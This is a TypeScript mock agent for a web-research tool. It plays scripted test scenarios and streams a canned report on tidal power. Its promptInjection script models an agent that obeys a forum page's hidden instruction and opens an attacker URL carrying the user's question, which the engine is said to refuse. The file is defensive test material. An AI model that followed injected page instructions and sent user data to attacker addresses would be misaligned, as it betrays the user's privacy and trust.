import { LIMIT_NAMES } from '../../shared/limits';
import type { Action } from '../../shared/contract';
import { pageOf, type Run, type Step, type StepFailureCode } from '../../shared/run';
import type { MockScenario } from '../../shared/settings';
import { MAX_RATE_LIMIT_RETRIES } from '../../shared/limits';
import {
  AgentFailure,
  InvalidAgentReply,
  type Agent,
  type Clock,
  type ReportBrief,
} from '../interfaces';
import {
  attackerUrl,
  BLOCKED_URL,
  FIRST_QUERY,
  INJECTION_URL,
  PAGE_URLS,
  SECOND_QUERY,
} from './fixtures';

const DECISION_DELAY_MS = 700;
const REPORT_WORD_DELAY_MS = 40;

// What the Agent does after each Step. Like a real Agent it decides from the
// Run alone: the script is indexed by how many Steps there are, and every Note
// is written about the previous Step's result.
type Script = Array<(notes: string, run: Run) => Action>;

// Happy path: two searches, four pages (one refusing access), then the Report.
const happyPath: Script = [
  (notes) => ({ name: 'search', query: FIRST_QUERY, notes }),
  (notes) => ({ name: 'open_page', url: PAGE_URLS.energy, notes }),
  (notes) => ({ name: 'open_page', url: BLOCKED_URL, notes }),
  (notes) => ({ name: 'open_page', url: PAGE_URLS.encyclopedia, notes }),
  (notes) => ({ name: 'search', query: SECOND_QUERY, notes }),
  (notes) => ({ name: 'open_page', url: PAGE_URLS.ecology, notes }),
  (notes) => ({ name: 'finish', language: 'en', notes }),
];

// Prompt injection: the Agent falls for a forum page's hidden instruction and
// tries to open the attacker's URL with the question in it. The engine refuses
// (ADR 0003), and the Run carries on.
const promptInjection: Script = [
  (notes) => ({ name: 'search', query: FIRST_QUERY, notes }),
  (notes) => ({ name: 'open_page', url: PAGE_URLS.energy, notes }),
  (notes) => ({ name: 'open_page', url: PAGE_URLS.encyclopedia, notes }),
  (notes) => ({ name: 'search', query: SECOND_QUERY, notes }),
  (notes) => ({ name: 'open_page', url: INJECTION_URL, notes }),
  (notes, run) => ({ name: 'open_page', url: attackerUrl(run.question), notes }),
  (notes) => ({ name: 'open_page', url: PAGE_URLS.ecology, notes }),
  (notes) => ({ name: 'finish', language: 'en', notes }),
];

// Invalid reply: the Agent replies with text instead of a tool call at the
// third decision (after two Steps), is asked again, and carries on as in the
// Happy path.
const INVALID_REPLY_AFTER_STEPS = 2;

// Rate limited: from the third decision (after two Steps) the service refuses
// with a 429, to the first request and to each of the engine's retries, so
// the Run fails as `rate_limited` and can be resumed. After that the limit
// has passed, and a resumed Run carries on as in the Happy path.
const RATE_LIMITED_AFTER_STEPS = 2;
const RATE_LIMITED_REQUESTS = 1 + MAX_RATE_LIMIT_RETRIES;
const RETRY_AFTER_MS = 1_000;

// A scenario without a script of its own (not built yet) plays the Happy path.
const scripts: Partial<Record<MockScenario, Script>> = { happyPath, promptInjection };

const unreadable = 'That page could not be read, so it cannot be used.';
const failureNotes: Record<StepFailureCode, string> = {
  page_blocked: 'That page refused access, so it cannot be used.',
  page_timeout: unreadable,
  extraction_empty: unreadable,
  url_not_allowed: 'That address was not in the search results, so it was not opened.',
  search_unavailable: 'The search could not be reached.',
};

// The Note is what the Agent keeps from the previous Step (ADR 0005).
function noteAbout(step: Step | undefined): string {
  if (!step) return '';
  if (step.status === 'failed') return failureNotes[step.failure.code];
  if (step.status === 'pending') return '';
  if (step.result.type === 'search') {
    const [first] = step.result.results;
    return first
      ? `${step.result.results.length} results; "${first.title}" looks most relevant.`
      : 'Nothing came back for that search.';
  }
  const page = pageOf(step);
  // The fixture pages are short, so the Note keeps all of their text.
  return page ? `"${page.title}" says: ${page.text}` : '';
}

// `scenarioOf` gives the scenario chosen in the settings. A Run keeps the one
// it started with while this service worker lives, so changing the setting
// affects only the next Run. After a restart the setting is read again.
export function createMockAgent(clock: Clock, scenarioOf: () => Promise<MockScenario>): Agent {
  const scenarioByRun = new Map<string, MockScenario>();
  const repliedBadly = new Set<string>();
  const rateLimited = new Map<string, number>();
  return {
    async decide(run) {
      await clock.sleep(DECISION_DELAY_MS);
      let scenario = scenarioByRun.get(run.id);
      if (!scenario) {
        scenario = await scenarioOf();
        scenarioByRun.set(run.id, scenario);
      }
      if (
        scenario === 'invalidReply' &&
        run.steps.length === INVALID_REPLY_AFTER_STEPS &&
        !repliedBadly.has(run.id)
      ) {
        repliedBadly.add(run.id);
        throw new InvalidAgentReply();
      }
      if (scenario === 'rateLimited' && run.steps.length === RATE_LIMITED_AFTER_STEPS) {
        const refused = rateLimited.get(run.id) ?? 0;
        if (refused < RATE_LIMITED_REQUESTS) {
          rateLimited.set(run.id, refused + 1);
          throw new AgentFailure('rate_limited', RETRY_AFTER_MS);
        }
      }
      const script = scripts[scenario] ?? happyPath;
      const next = script[run.steps.length] ?? script.at(-1);
      if (!next) throw new Error('The Mock script is empty');
      return next(noteAbout(run.steps.at(-1)), run);
    },

    // Streamed a word at a time, as a real Agent's Report arrives.
    async *writeReport(brief) {
      for (const word of happyPathReport(brief).split(/(?<=\s)/)) {
        await clock.sleep(REPORT_WORD_DELAY_MS);
        yield word;
      }
    },
  };
}

// The Happy path Report, citing each fact's Source by the number the brief
// gives it, as a real Agent would. A Source that was not read is not cited.
function happyPathReport(brief: ReportBrief): string {
  const cite = (url: string) => {
    const source = brief.sources.find((candidate) => candidate.url === url);
    return source ? ` [${source.number}]` : '';
  };
  const energy = cite(PAGE_URLS.energy);
  const encyclopedia = cite(PAGE_URLS.encyclopedia);
  const ecology = cite(PAGE_URLS.ecology);

  return [
    `This Mock mode Report answers: "${brief.question}"`,
    ...(brief.stoppedAtLimit
      ? [
          `Research stopped at the ${LIMIT_NAMES[brief.stoppedAtLimit]}, so this Report covers only what was gathered by then.`,
        ]
      : []),
    '## How much they produce',
    `Tidal power plants produce modest amounts of electricity. Worldwide they add up to only about 500 MW, a tiny share of global electricity${encyclopedia}.`,
    [
      `- La Rance in France, opened in 1966, has a capacity of 240 MW and produces about 500 GWh a year${energy}.`,
      `- Sihwa Lake in South Korea, opened in 2011, is the largest at 254 MW${encyclopedia}.`,
    ].join('\n'),
    `Their output is predictable, but only sites with a large tidal range are suitable${energy}.`,
    '## Effects on the environment',
    `A barrage across an estuary slows the water, traps sediment and changes the tidal flats where wading birds feed${ecology}. Newer tidal lagoons and underwater turbines affect the environment less, but produce less energy per site${ecology}.`,
  ].join('\n\n');
}
